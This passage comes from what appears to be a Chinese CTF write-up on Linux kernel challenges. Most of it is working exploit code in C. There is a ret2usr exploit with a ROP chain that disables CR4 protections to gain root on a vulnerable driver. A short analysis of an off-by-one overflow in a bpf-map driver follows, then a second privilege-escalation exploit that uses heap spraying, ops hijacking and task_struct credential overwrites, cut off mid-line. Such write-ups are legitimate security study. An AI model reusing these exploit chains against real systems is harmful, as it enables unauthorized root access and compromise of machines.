,
 
isprint
(
buf8
[
i 
*
 
8
 
+
 j
]
)
 
?
 buf8
[
i 
*
 
8
 
+
 j
]
 
:
 
'.'
)
;

 
}

 
puts
(
""
)
;

 
}

}

/* root checker and shell poper */

void
 
get_root_shell
(
void
)

{

 
if
(
getuid
(
)
)
 
{

 
puts
(
"\033[31m\033[1m[x] Failed to get the root!\033[0m"
)
;

 
sleep
(
2
)
;

 
exit
(
EXIT_FAILURE
)
;

 
}

 
puts
(
"\033[32m\033[1m[+] Successful to get the root. \033[0m"
)
;

 
puts
(
"\033[34m\033[1m[*] Execve root shell now...\033[0m"
)
;

 
 
system
(
"/bin/sh"
)
;

 
 
/* to exit the process normally, instead of segmentation fault */

 
exit
(
EXIT_SUCCESS
)
;

}

/* userspace status saver */

size_t user_cs
,
 user_ss
,
 user_rflags
,
 user_sp
;

void
 
save_status
(
)

{

 
asm
 
volatile
 
(

 
"mov user_cs, cs;"

 
"mov user_ss, ss;"

 
"mov user_sp, rsp;"

 
"pushf;"

 
"pop user_rflags;"

 
)
;

 
puts
(
"\033[34m\033[1m[*] Status has been saved.\033[0m"
)
;

}

/* bind the process to specific core */

void
 
bind_core
(
int
 core
)
 
{

 cpu_set_t cpu_set
;

 
CPU_ZERO
(
&
cpu_set
)
;

 
CPU_SET
(
core
,
 
&
cpu_set
)
;

 
sched_setaffinity
(
getpid
(
)
,
 
sizeof
(
cpu_set
)
,
 
&
cpu_set
)
;

 
printf
(
"\033[34m\033[1m[*] Process binded to core \033[0m%d\n"
,
 core
)
;

}

typedef
 
struct
 
req
 
{

 
unsigned
 
long
 kernel_addr
;

 
unsigned
 
long
 user_addr
;

}
req
;

size_t g_commit_creds 
=
 
0
;

size_t g_find_task_by_vpid 
=
 
0
;

size_t g_switch_task_namespace 
=
 
0
;

size_t g_copy_fs_struct 
=
 
0
;

size_t g_init_cred 
=
 
0
;

size_t g_init_fs 
=
 
0
;

size_t g_init_nsproxy
=
 
0
;

int
 
(
*
commit_creds_kfunc
)
(
void
 
*
cred
)
;

void
*
 
(
*
find_task_by_vpid_kfunc
)
(
int
 pid
)
;

void
 
(
*
switch_task_namespace_kfunc
)
(
void
 
*
p
,
 
void
*
 
new
)
;

void
*
 
(
*
copy_fs_struct_kfunc
)
(
void
*
 old
)
;

int
 pid 
=
 
0
;

void
 
ret2usr_attack
(
void
)

{

 commit_creds_kfunc 
=
 
(
int
 
(
*
)
(
void
*
)
)
 g_commit_creds
;

 find_task_by_vpid_kfunc 
=
 
(
void
*
 
(
*
)
(
int
)
)
 g_find_task_by_vpid
;

 switch_task_namespace_kfunc 
=
 
(
void
 
(
*
)
(
void
*
,
 
void
*
)
)
 g_switch_task_namespace
;

 copy_fs_struct_kfunc 
=
 
(
void
*
 
(
*
)
(
void
*
)
)
 g_copy_fs_struct
;

 
(
*
commit_creds_kfunc
)
(
g_init_cred
)
;

 
void
*
 task 
=
 
find_task_by_vpid_kfunc
(
1
)
;

 
switch_task_namespace_kfunc
(
task
,
 g_init_nsproxy
)
;

 
void
*
 new_fs 
=
 
copy_fs_struct_kfunc
(
g_init_fs
)
;

 
void
*
 current 
=
 
find_task_by_vpid_kfunc
(
pid
)
;

 
*
(
size_t
*
)
(
(
size_t
)
current
+
0x798
)
 
=
 new_fs
;

 
asm
 
volatile
(

 
"mov rax, user_ss;"

 
"push rax;"

 
"mov rax, user_sp;"

 
"sub rax, 8;"
 
/* stack balance */

 
"push rax;"

 
"mov rax, user_rflags;"

 
"push rax;"

 
"mov rax, user_cs;"

 
"push rax;"

 
"lea rax, get_root_shell;"

 
"push rax;"

 
"swapgs;"

 
"iretq;"

 
)
;

}

int
 
main
(
)
 
{

 
 
save_status
(
)
;

 
bind_core
(
0
)
;

 pid 
=
 
getpid
(
)
;

 
char
 buf
[
0x100000
]
 
=
 
{
 
0
 
}
;

 
unsigned
 
long
*
 pbuf 
=
 buf
;

 
int
 fd 
=
 
open
(
"/dev/wmeasyker"
,
 O_RDWR
)
;

 
if
 
(
fd 
<=
 
0
)

 
err_exit
(
"Failed to open /dev/wmeasyker"
)
;

 
unsigned
 
long
 addr 
=
 
0
;

 req req 
=
 
{
 
.
user_addr 
=
 
&
addr
,
 
.
kernel_addr 
=
 
0xfffffe0000000000
+
4
}
;

 
ioctl
(
fd
,
 
0x8888
,
 
&
req
)
;

 
unsigned
 
long
 kbase 
=
 addr 
-
 
0x1008e00
;

 
unsigned
 
long
 koffset 
=
 kbase 
-
 
0xffffffff81000000
;

 
unsigned
 
long
 name_addr 
=
 kbase 
+
 
0x18aa010
 
+
 
0x1000
*
0xa50
 
+
 
(
(
unsigned
 
long
)
buf
&
0xfff
)
;

 
hexx
(
"buf_addr"
,
 buf
)
;

 
hexx
(
"addr"
,
 addr
)
;

 
hexx
(
"koffset"
,
 koffset
)
;

 
hexx
(
"kbase"
,
 kbase
)
;

 
hexx
(
"name_addr"
,
 name_addr
)
;

 
unsigned
 
long
 pop_rdi 
=
 
0x301db9
 
+
 kbase
;

 
unsigned
 
long
 ret 
=
 
0xffffffff8100041e
 
+
 koffset
;
 
// ret;

 
unsigned
 
long
 init_cred 
=
 
0x1a50f60
 
+
 kbase
;

 
unsigned
 
long
 commit_creds 
=
 
0xc38b0
 
+
 kbase
;

 g_init_cred 
=
 init_cred
;

 g_commit_creds 
=
 commit_creds
;

 g_init_fs 
=
 
0xffffffff82b6de20
+
koffset
;

 g_init_nsproxy 
=
 
0xffffffff82a50a80
+
koffset
;

 g_copy_fs_struct 
=
 
0xffffffff81357c40
+
koffset
;

 g_find_task_by_vpid 
=
 
0xffffffff810b8ce0
+
koffset
;

 g_switch_task_namespace 
=
 
0xffffffff810c1670
+
koffset
;

 
//hexx("pop_rdi", pop_rdi);

 
 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x100000
 
/
 
8
;
 i
++
)
 
{

 pbuf
[
i
]
 
=
 ret
;

 
}

 
// ======> gadget 找不到放弃(: 悲

 
unsigned
 
int
 idx 
=
 
0
;

// pbuf[0x8000 / 8 - 0x500+idx++] = pop_rdi;

// pbuf[0x8000 / 8 - 0x500+idx++] = init_cred;

// pbuf[0x8000 / 8 - 0x500+idx++] = commit_creds;

// pbuf[0x8000 / 8 - 0x500+idx++] = pop_rdi;

// pbuf[0x8000 / 8 - 0x500+idx++] = 1;

 
// 0xffffffff810b8ce0: find_task_by_vpid

 
// 0xffffffff810ecf03: pop rcx; ret;

 
// 0

 
// 0xffffffff81024fcc: push rax; ret;

 
// pop_rdi

 
// 0xffffffff810382d2: push rsi; ret;

 
// 0xffffffff82a50a80 D init_nsprox

 
// 0xffffffff810c1670 T switch_task_namespace

 
// pop_rdi

 
// 0xffffffff82b6de20 D init_fs

 
// 0xffffffff81357c40 T copy_fs_struct

 
// push_rax

 
// 0xffffffff8106a167: pop rbx; ret;

 
// pop_rdi

 
// getpid()

 
// find_task_by_vpid

 
// pop_rcx

 
// current->fs

 
 
// 还是想办法 ret2usr 吧(:

 
// ========> 搞半天发现 0xffffffff81301d42 是只读的(: 悲 

 
//hexx("mov cr4, rdi", 0xffffffff81049426 + koffset);

 
unsigned
 
long
 execbuf 
=
 
mmap
(
0
,
 
0x1000
,
 PROT_READ
|
PROT_WRITE
|
PROT_EXEC
,
 MAP_PRIVATE
|
MAP_ANONYMOUS
,
 
-
1
,
 
0
)
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x1000
 
/
 
8
;
 i
++
)
 
{

 
*
(
size_t
*
)
(
execbuf 
+
 i
*
8
)
 
=
 ret
;

 
}

 pbuf 
=
 execbuf
;

 pbuf
[
256
+
idx
++
]
 
=
 
0xffffffff81004d20
+
koffset
;

 pbuf
[
256
+
idx
++
]
 
=
 ret2usr_attack
;

 pbuf
[
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
256
+
idx
++
]
 
=
 
0xffffffff8106a167
+
koffset
;
 
// pop_rbx ; ret

 pbuf
[
256
+
idx
++
]
 
=
 
0x6f0
;

 pbuf
[
256
+
idx
++
]
 
=
 
0xffffffff81301d42
+
koffset
;
 
// pop rdx ; ret

 pbuf
[
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
 
256
+
idx
++
]
 
=
 
0xffffffff81efe18a
+
koffset
;

 idx 
=
 
0
;

 pbuf 
=
 buf
;

 
hexx
(
"execbuf"
,
 execbuf
)
;

 
 
/*
 pbuf[0x8000 / 8 - 0x500+idx++] = pop_rdi;
 pbuf[0x8000 / 8 - 0x500+idx++] = kbase+0x18067f0;
 pbuf[0x8000 / 8 - 0x500+idx++] = 0xffffffff8165a0a7 + koffset; // pop_rsi
 pbuf[0x8000 / 8 - 0x500+idx++] = 0xffffffff81049437 + koffset;
 pbuf[0x8000 / 8 - 0x500+idx++] = 0xffffffff81301d42 + koffset; // pop rdx ; ret
 pbuf[0x8000 / 8 - 0x500+idx++] = 4;
 pbuf[0x8000 / 8 - 0x500+idx++] = 0xffffffff81f2cb00 + koffset; // copy
 pbuf[0x8000 / 8 - 0x500+idx++] = pop_rdi;
 pbuf[0x8000 / 8 - 0x500+idx++] = 0x6f0;
 pbuf[0x8000 / 8 - 0x500+idx++] = 0xffffffff81049426 + koffset; // mov cr4, rdi ; jmp 0xffffffff81049445
 pbuf[0x8000 / 8 - 0x500+idx++] = execbuf;
 */

 
// =========> 找到一个不错的 mov cr4,rbx gadget 我终于笑了(:

 
/* 
 0xffffffff81004d20: pop r8
 0xffffffff81004d22: pop rax
 0xffffffff81004d23: pop rcx
 0xffffffff81004d24: pop rdx
 0xffffffff81004d25: pop rsi
 0xffffffff81004d26: pop rdi
 0xffffffff81004d27: pop rbp
 0xffffffff81004d28: ret
 
 0xffffffff81efe18a: mov cr4,rbx
 0xffffffff81efe18d: test rdx,rdx
 0xffffffff81efe190: je 0xffffffff81efe1a9
 0xffffffff81efe192: mov rsi,QWORD PTR [rdx]
 0xffffffff81efe195: mov rdi,QWORD PTR [rdx+0x8]
 0xffffffff81efe199: mov rcx,0x200
 0xffffffff81efe1a0: rep movs QWORD PTR es:[rdi],QWORD PTR ds:[rsi]
 0xffffffff81efe1a3: mov rdx,QWORD PTR [rdx+0x10]
 0xffffffff81efe1a7: jmp 0xffffffff81efe18d
 0xffffffff81efe1a9: jmp r8
 */

 
 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x100000
 
/
 
0x1000
;
 i
++
)
 
{

 
strcpy
(
buf
+
i
*
0x1000
,
 
"XiaozaYaPwner"
)
;

 idx 
=
 
0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0xffffffff81004d20
+
koffset
;

// pbuf[i*0x1000/8 + 256+idx++] = execbuf;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 ret2usr_attack
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0xffffffff8106a167
+
koffset
;
 
// pop_rbx ; ret

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0x6f0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0xffffffff81301d42
+
koffset
;
 
// pop rdx ; ret

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0
;

 pbuf
[
i
*
0x1000
/
8
 
+
 
256
+
idx
++
]
 
=
 
0xffffffff81efe18a
+
koffset
;

 
}

 
hexx
(
"mov cr4,rbx"
,
 
0xffffffff81efe18a
+
koffset
)
;

 
//memset(buf, 'X', sizeof(buf));

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x100
;
 i
++
)
 
{

 
if
 
(
prctl
(
PR_SET_NAME
,
 buf
,
 
0
,
 
0
,
 
0
)
 
!=
 
0
)
 
{

 
err_exit
(
"cannot set name"
)
;

 
}

 
}

 

// getchar();

 
ioctl
(
fd
,
 
0x9999
,
 
&
name_addr
)
;

 
getchar
(
)
;

 
puts
(
"[!] EXP END!"
)
;

 
return
 
0
;

}
```

### WMKbpf

漏洞分析

总共是4个功能，map_init、del_cmd用于将bpf map载入数组，write_cmd和read_cmd用于操作map。

查看map_init会发现有类型和value_size限制，必须保证是BPF_MAP_ARRAY_TYPE，且size大于3。

read_cmd调用map_lookup_elem来获取数据。

write_cmd则是直接获取value指针并往里面写入数据

这里的write_cmd存在漏洞，可以看到循环退出条件是v19 < v14，v14是循环索引，实际上等于v14 <= v19则继续，v19代表轮数，这里很明显多了1轮，从而导致溢出。

利用思路

先得了解到array类型的bpf map，其elem_size会向上8字节对齐，堆块构造需要注意到这一点。

这里因为只有一轮的溢出，所以我们要尽可能的设置我们的array足够大，才能更好的淹没下一个堆块的大部分内容。bpf_array本身具有0x150的大小，因此我们选择申请构造0x400大小的堆块。

开了nsjail沙盒，限制了很多系统调用，这里我们尽可能的只使用bpf的结构体进行利用。而bpf_array.bpf_map的首8字节是我们的ops，可以通过溢出控制这个ops进行利用。

还需要知道本题只开了kaslr，其地址的低3个字节都不会参与随机化，因此我们可以通过构造将溢出的字节数控制到1-3个字节来实现指针劫持。

由此可以通过申请value_size=0x159, max_entries=1来构造淹没两字节的堆块。

```cpp
0x150
 
+
 
0x159
*
2
 
=
 
0x402
```

先前有提到read_cmd会调用map_lookup_elem的函数指针，如果我们可以通过控制ops的低两个字节，就可以让其调用ops中的任意函数。

我们选择劫持ops使其减去0x48指向我们的array_map_free，从而释放我们的bpf_array。

之后我们只需要再堆喷申请一个BPF_MAP_TYPE_ARRAY_OF_MAP类型的bpf map，就可以往value上写入一个bpf_map指针。

而其map_lookup_elem对应的函数是array_of_map_lookup_elem，它会调用我们普通array的map_lookup_elem函数返回*value。

这样调用read_cmd时，它会将*value对应的bpf_map返回给v13，之后会返回v13前4字节的数据给用户，而bpf_map的前4字节刚好对应ops的低4字节，又因为kaslr情况下内核text段地址高4字节固定为0xffffffff，这使得我们可以成功泄露内核地址信息。

之后可以通过如下构造，淹没下一个chunk前0x250个字节进行整个bpf_map的劫持。

```cpp
0x150
+
0x280
*
2
 
=
 
0x650
```

只需要维持ops是正常的，再把max_entries设置足够大，index_mask设置为0xffffffff，并保持各个成员变量的不变，就可以进行任意范围的越界读写了。

之后去遍历堆空间找到用户的task_struct修改cred、fs_struct、nsproxy分别为init_cred、init_fs、init_nsproxy即可实现提权。

利用流程

先在堆风水的情况下，申请0x159*1的bpf_array，保证后面的堆块也是bpf_array，且给每个堆块都写入一点特殊标识内容。

利用write_cmd写入0x159*2=0x2b2的数据淹没下一个bpf_array的前2个字节让其map_lookup_elem对应的函数指针为map_free。

调用map_init、read_cmd，检查read_cmd返回给用户空间的值，如果是前面对应的特殊标识就调用del_cmd清空指针继续遍历，反之不是前面对应的特殊标识就代表调用了map_free，此时map_init已经将freed_map放入数组中。

大量堆喷array_of_map类型的bpf_array，使得我们前面释放的freed_map又被重新申请到，并将一个array_map指针写入该freed_map（freed_map上会保存array_map的指针）。又因为freed_map指针被保存在了我们驱动的数组中，可以调用read_cmd获取内容，刚好能得到ops的前4字节泄露内核基地址。

再构造0x280*1的bpf_array，淹没下一个bpf_array，保证ops等其他成员正常，劫持index_mask、max_entries以及value_size实现大范围越界读写，修改task_struct提权。

Exp

```cpp
#
include
 
<stdio.h>

#
include
 
<stdlib.h>

#
include
 
<ctype.h>

#
include
 
<signal.h>

#
include
 
<fcntl.h>

#
include
 
<stdint.h>

#
include
 
<sys/ioctl.h>

#
include
 
<sys/prctl.h>

#
include
 
<linux/sched.h>

#
include
 
<unistd.h>

#
include
 
<wait.h>

#
include
 
"bpf.h"

typedef
 
struct
 
_ioctl_arg
{

 
uint32_t
 idx
;

 
uint32_t
 fd
;

 
uint64_t
 size
;

 
uint64_t
 buffer
;

}
 ioctl_arg
,
 
*
pioctl_arg
;

unsigned
 
long
 user_rip
,
 user_ss
,
 user_sp
,
 user_cs
,
 user_rflags
;

int
 ko_fd
;

uint64_t
 kernelbase
,
 init_nsproxy 
=
 
0x2c729c0
,
 init_cred 
=
 
0x2c72ea0
;

void
 
error_quit
(
const
 
char
*
 msg
)
 
{

 
perror
(
msg
)
;

 
del_cmd
(
0
)
;

 
del_cmd
(
1
)
;

 
exit
(
0
)
;

}

void
 
get_shell
(
)
 
{

 
printf
(
"\033[35mGetShell Success!\033[0m\n"
)
;

 
int
 fd 
=
 
open
(
"/flag"
,
 
0
)
;

 
char
 flag
[
0x100
]
 
=
 
{
 
0
 
}
;

 
read
(
fd
,
 flag
,
 
0x100
)
;

 
puts
(
flag
)
;

 
return
;

}

void
 
binary_dump
(
char
*
 buf
,
 size_t size
,
 
long
 
long
 base_addr
)
 
{

 
printf
(
"\033[33mDump:\n\033[0m"
)
;

 
char
*
 ptr
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 size 
/
 
0x20
;
 i
++
)
 
{

 ptr 
=
 buf 
+
 i 
*
 
0x20
;

 
printf
(
"0x%016llx: "
,
 base_addr 
+
 i 
*
 
0x20
)
;

 
for
 
(
int
 j 
=
 
0
;
 j 
<
 
4
;
 j
++
)
 
{

 
printf
(
"0x%016llx "
,
 
*
(
long
 
long
*
)
(
ptr 
+
 
8
 
*
 j
)
)
;

 
}

 
printf
(
" "
)
;

 
for
 
(
int
 j 
=
 
0
;
 j 
<
 
0x20
;
 j
++
)
 
{

 
printf
(
"%c"
,
 
isprint
(
ptr
[
j
]
)
 
?
 ptr
[
j
]
 
:
 
'.'
)
;

 
}

 
putchar
(
'\n'
)
;

 
}

 
if
 
(
size 
%
 
0x20
 
!=
 
0
)
 
{

 
int
 k 
=
 size 
-
 size 
%
 
0x20
;

 
printf
(
"0x%016llx: "
,
 base_addr 
+
 k
)
;

 ptr 
=
 buf 
+
 k
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<=
 
(
size 
-
 k
)
 
/
 
8
;
 i
++
)
 
{

 
printf
(
"0x%016llx "
,
 
*
(
long
 
long
*
)
(
ptr 
+
 
8
 
*
 i
)
)
;

 
}

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
3
 
-
 
(
size 
-
 k
)
 
/
 
8
;
 i
++
)
 
{

 
printf
(
"%19c"
,
 
' '
)
;

 
}

 
printf
(
" "
)
;

 
for
 
(
int
 j 
=
 
0
;
 j 
<
 size 
-
 k
;
 j
++
)
 
{

 
printf
(
"%c"
,
 
isprint
(
ptr
[
j
]
)
 
?
 ptr
[
j
]
 
:
 
'.'
)
;

 
}

 
putchar
(
'\n'
)
;

 
}

}

void
 
save_user_land
(
)
 
{

 
__asm__
(

 
".intel_syntax noprefix;"

 
"mov user_cs,cs;"

 
"mov user_sp,rsp;"

 
"mov user_ss,ss;"

 
"pushf;"

 
"pop user_rflags;"

 
".att_syntax;"

 
)
;

 user_rip 
=
 
(
unsigned
 
long
)
get_shell
;

 
puts
(
"\033[34mUser land saved.\033[0m"
)
;

 
printf
(
"\033[34muser_ss:0x%llx\033[0m\n"
,
 user_ss
)
;

 
printf
(
"\033[34muser_sp:0x%llx\033[0m\n"
,
 user_sp
)
;

 
printf
(
"\033[34muser_rflags:0x%llx\033[0m\n"
,
 user_rflags
)
;

 
printf
(
"\033[34muser_cs:0x%llx\033[0m\n"
,
 user_cs
)
;

 
printf
(
"\033[34muser_rip:0x%llx\033[0m\n"
,
 user_rip
)
;

 
if
 
(
prctl
(
PR_SET_NAME
,
 
"0rb1t123"
,
 
0
,
 
0
,
 
0
)
 
!=
 
0
)
 
{

 
printf
(
"Could not set name"
)
;

 
}

}

void
 
circle_print
(
char
 buf
[
]
,
 
int
 line_size
,
 
int
 size
)
 
{

 
int
 l 
=
 
0
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 size
;
 i
++
,
 l
++
)
 
{

 
putchar
(
buf
[
i
]
)
;

 
if
 
(
buf
[
i
]
 
==
 
'\n'
)

 l 
=
 
0
;

 
if
 
(
(
l 
+
 
1
)
 
%
 line_size 
==
 
0
)
 
{

 
putchar
(
'\n'
)
;

 
}

 
}

}

int
 
spawn_processes
(
pid_t 
*
processes
)

{

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x100
;
 i
++
)

 
{

 pid_t child 
=
 
fork
(
)
;

 
if
 
(
child 
==
 
0
)
 
{

 
if
 
(
prctl
(
PR_SET_NAME
,
 
"0rb1t123"
,
 
0
,
 
0
,
 
0
)
 
!=
 
0
)
 
{

 
puts
(
"Could not set name"
)
;

 
}

 uid_t old 
=
 
getuid
(
)
;

 
kill
(
getpid
(
)
,
 SIGSTOP
)
;

 uid_t uid 
=
 
getuid
(
)
;

 
while
 
(
getuid
(
)
 
!=
 
0
)
 
;

 
if
 
(
uid 
==
 
0
 
&&
 old 
!=
 uid
)
 
{

 
char
 buf
[
0x100
]
 
=
 
{
0
}
;

 
int
 fd 
=
 
open
(
"/dev/vda"
,
 O_RDONLY
)
;

 
if
 
(
fd 
<
 
0
)
{

 
puts
(
"File open error."
)
;

 
exit
(
1
)
;

 
}

 
read
(
fd
,
 buf
,
 
0x100
)
;

 
write
(
1
,
 buf
,
 
0x100
)
;

 
}

 
exit
(
uid
)
;

 
}

 
if
 
(
child 
<
 
0
)
 
{

 
return
 child
;

 
}

 processes
[
i
]
 
=
 child
;

 
}

 
return
 
0
;

}

int
 
spawn_root_shell
(
pid_t 
*
processes
)

{

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x100
;
 i
++
)

 
{

 
kill
(
processes
[
i
]
,
 SIGCONT
)
;

 
}

 
while
(
wait
(
NULL
)
 
>
 
0
)
;

 
return
 
0
;

}

int
 
create_bpf_array_of_map
(
int
 fd
,
 
int
 key_size
,
 
int
 value_size
,
 
int
 max_entries
)
 
{

 
union
 bpf_attr attr 
=
 
{

 
.
map_type 
=
 BPF_MAP_TYPE_ARRAY_OF_MAPS
,

 
.
key_size 
=
 key_size
,

 
.
value_size 
=
 value_size
,

 
.
max_entries 
=
 max_entries
,

 
// .map_flags = BPF_F_MMAPABLE,

 
.
inner_map_fd 
=
 fd
,

 
}
;

 
int
 map_fd 
=
 
syscall
(
SYS_bpf
,
 BPF_MAP_CREATE
,
 
&
attr
,
 
sizeof
(
attr
)
)
;

 
if
 
(
map_fd 
<
 
0
)
 
{

 
return
 
-
1
;

 
}

 
return
 map_fd
;

}

void
 
map_init
(
uint32_t
 idx
,
 
uint32_t
 fd
)
{

 ioctl_arg arg
;

 arg
.
idx 
=
 idx
;

 arg
.
fd 
=
 fd
;

 
if
 
(
ioctl
(
ko_fd
,
 
0xDEEFBEAD
,
 
&
arg
)
 
<
 
0
)
{

 
error_quit
(
"map_init error"
)
;

 
}

}

void
 
del_cmd
(
uint32_t
 idx
)
{

 ioctl_arg arg
;

 arg
.
idx 
=
 idx
;

 
if
 
(
ioctl
(
ko_fd
,
 
0xBEEFDFFA
,
 
&
arg
)
 
<
 
0
)
{

 
error_quit
(
"del_cmd error"
)
;

 
}

}

void
 
write_cmd
(
uint32_t
 idx
,
 
uint64_t
 size
,
 
char
 
*
buffer
)
{

 ioctl_arg arg
;

 arg
.
idx 
=
 idx
;

 arg
.
size 
=
 size
;

 arg
.
buffer 
=
 
(
uint64_t
)
buffer
;

 
if
 
(
ioctl
(
ko_fd
,
 
0xDEADBEEF
,
 
&
arg
)
 
<
 
0
)
{

 
error_quit
(
"write_cmd error"
)
;

 
}

}

void
 
read_cmd
(
uint32_t
 idx
,
 
uint32_t
 size
,
 
char
 
*
buffer
)
{

 ioctl_arg arg
;

 arg
.
idx 
=
 idx
;

 arg
.
size 
=
 size
;

 arg
.
buffer 
=
 
(
uint64_t
)
buffer
;

 
if
 
(
ioctl
(
ko_fd
,
 
0xBEABDEEF
,
 
&
arg
)
 
<
 
0
)
{

 
error_quit
(
"read_cmd error"
)
;

 
}

}

void
 
exploit
(
)
{

 ko_fd 
=
 
open
(
"/dev/vuln"
,
 O_RDWR
)
;

 
char
 inbuf
[
0x1000
]
 
=
 
{
0
}
,
 outbuf
[
0x1008
]
 
=
 
{
0
}
;

 
int
 spray_fd
[
0x200
]
;

 
uint64_t
 
*
ibuf 
=
 
(
uint64_t
*
)
inbuf
;

 
int
 array_fd 
=
 
-
1
;

 
int
 key 
=
 
0
,
 vuln_fd 
=
 
-
1
;

 
uint64_t
 val 
=
 
0xdeadbeef
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x20
;
 i
++
)
{

 spray_fd
[
i
]
 
=
 
bpf_create_map
(
BPF_MAP_TYPE_ARRAY
,
 
sizeof
(
int
)
,
 
0x8
,
 
0x40
,
 
0
)
;

 
if
 
(
spray_fd
[
i
]
 
<
 
0
)
{

 
error_quit
(
"BPF_MAP_TYPE_ARRAY error"
)
;

 
}

 
bpf_update_elem
(
spray_fd
[
i
]
,
 
&
key
,
 
&
val
,
 
0
)
;

 
}

 array_fd 
=
 
bpf_create_map
(
BPF_MAP_TYPE_ARRAY
,
 
sizeof
(
int
)
,
 
0x159
,
 
0x1
,
 
0
)
;

 
if
 
(
array_fd 
<
 
0
)
{

 
error_quit
(
"BPF_MAP_TYPE_ARRAY error"
)
;

 
}

 
for
 
(
int
 i 
=
 
0x20
;
 i 
<
 
0x40
;
 i
++
)
{

 spray_fd
[
i
]
 
=
 
bpf_create_map
(
BPF_MAP_TYPE_ARRAY
,
 
sizeof
(
int
)
,
 
0x8
,
 
0x40
,
 
0
)
;

 
if
 
(
spray_fd
[
i
]
 
<
 
0
)
{

 
error_quit
(
"BPF_MAP_TYPE_ARRAY error"
)
;

 
}

 
bpf_update_elem
(
spray_fd
[
i
]
,
 
&
key
,
 
&
val
,
 
0
)
;

 
}

 
map_init
(
0
,
 array_fd
)
;

 
*
(
uint16_t
*
)
&
inbuf
[
0x2b0
]
 
=
 
0x2840
-
0x48
;

 
write_cmd
(
0
,
 
0x159
,
 inbuf
)
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x40
;
 i
++
)
{

 
map_init
(
1
,
 spray_fd
[
i
]
)
;

 
*
(
uint64_t
*
)
&
outbuf 
=
 
0
;

 
read_cmd
(
1
,
 
8
,
 outbuf
)
;

 
if
 
(
*
(
uint64_t
*
)
&
outbuf 
!=
 
0xdeadbeef
)
{

 vuln_fd 
=
 spray_fd
[
i
]
;

 
break
;

 
}

 
del_cmd
(
1
)
;

 
}

 
if
 
(
vuln_fd 
==
 
-
1
)
{

 
error_quit
(
"Failed to get the vuln fd"
)
;

 
}

 
for
 
(
int
 i 
=
 
0x40
;
 i 
<
 
0x50
;
 i
++
)
{

 spray_fd
[
i
]
 
=
 
create_bpf_array_of_map
(
array_fd
,
 
sizeof
(
int
)
,
 
4
,
 
0x40
)
;

 
if
 
(
spray_fd
[
i
]
 
<
 
0
)
{

 
error_quit
(
"BPF_MAP_TYPE_ARRAY_OF_MAP error"
)
;

 
}

 
if
 
(
bpf_update_elem
(
spray_fd
[
i
]
,
 
&
key
,
 
&
array_fd
,
 
0
)
<
0
)
{

 
error_quit
(
"BPF_UPDATE error"
)
;

 
}

 
}

 
uint64_t
 kernelbase 
=
 
0
;

 
read_cmd
(
1
,
 
8
,
 
&
outbuf
)
;

 
if
 
(
*
(
uint64_t
*
)
&
outbuf 
!=
 
0xdeadbeef
)
{

 kernelbase 
=
 
*
(
uint64_t
*
)
&
outbuf
;

 kernelbase 
+=
 
0xffffffff00000000
-
0x1c42840
;

 
printf
(
"kernelbase: %p\n"
,
 
(
void
*
)
kernelbase
)
;

 
}

 
else
{

 
error_quit
(
"Failed to get arraymap"
)
;

 
}

 
close
(
vuln_fd
)
;

 
for
 
(
int
 i 
=
 
0x50
;
 i 
<
 
0x80
;
 i
++
)
{

 spray_fd
[
i
]
 
=
 
bpf_create_map
(
BPF_MAP_TYPE_ARRAY
,
 
sizeof
(
int
)
,
 
0x280
,
 
0x1
,
 
0
)
;

 
if
 
(
spray_fd
[
i
]
 
<
 
0
)
{

 
error_quit
(
"BPF_MAP_TYPE_ARRAY error"
)
;

 
}

 
}

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
]
 
=
 kernelbase 
+
 
0x1c42840
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x18
]
 
=
 
2
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x1C
]
 
=
 
4
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x20
]
 
=
 
0x100
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x24
]
 
=
 
0x100000
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x34
]
 
=
 
0x56
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x40
]
 
=
 
0x100000
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x80
]
 
=
 
1
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x88
]
 
=
 
1
;

 
*
(
uint64_t
*
)
&
inbuf
[
